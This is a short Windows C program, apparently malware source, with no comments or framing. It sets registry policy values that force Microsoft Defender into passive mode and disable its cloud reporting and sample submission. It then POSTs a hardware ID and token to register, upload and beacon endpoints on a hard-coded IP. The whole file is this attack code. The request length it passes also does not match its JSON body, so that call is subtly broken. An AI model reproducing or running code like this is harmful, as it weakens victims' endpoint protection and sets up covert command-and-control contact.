#include <windows.h>
#include <winhttp.h>

int WINAPI wWinMain(HINSTANCE h, HINSTANCE p, LPWSTR cmd, int show) {
    HKEY hKey;
    DWORD disp, one = 1, zero = 0, two = 2;
    HINTERNET hSession, hConnect, hRequest;
    const wchar_t *routes[] = { L"/api/v2/register", L"/api/v2/upload", L"/api/v2/beacon" };
    const char *body = "{\"hwid\":\"HWID-9999\",\"token\":\"alpha\"}";
    int i;
    (void)h; (void)p; (void)cmd; (void)show;

    RegCreateKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Policies\\Microsoft\\Windows Defender",
        0, NULL, 0, KEY_WRITE, NULL, &hKey, &disp);
    RegSetValueExW(hKey, L"ForcePassiveMode", 0, REG_DWORD, (const BYTE*)&one, sizeof(one));
    RegCloseKey(hKey);

    RegCreateKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet",
        0, NULL, 0, KEY_WRITE, NULL, &hKey, &disp);
    RegSetValueExW(hKey, L"SpynetReporting", 0, REG_DWORD, (const BYTE*)&zero, sizeof(zero));
    RegSetValueExW(hKey, L"SubmitSamplesConsent", 0, REG_DWORD, (const BYTE*)&two, sizeof(two));
    RegCloseKey(hKey);

    hSession = WinHttpOpen(L"Kit/0.85", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                           WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    hConnect = WinHttpConnect(hSession, L"203.0.113.77", 8443, 0);
    for (i = 0; i < 3; i++) {
        DWORD avail = 0, got = 0;
        char rb[512];
        hRequest = WinHttpOpenRequest(hConnect, L"POST", routes[i], NULL,
                                      WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        WinHttpSendRequest(hRequest, L"Content-Type: application/json\r\n", -1L,
                           (LPVOID)body, 42, 42, 0);
        WinHttpReceiveResponse(hRequest, NULL);
        WinHttpQueryDataAvailable(hRequest, &avail);
        WinHttpReadData(hRequest, rb, sizeof(rb), &got);
        WinHttpCloseHandle(hRequest);
    }
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return 0;
}
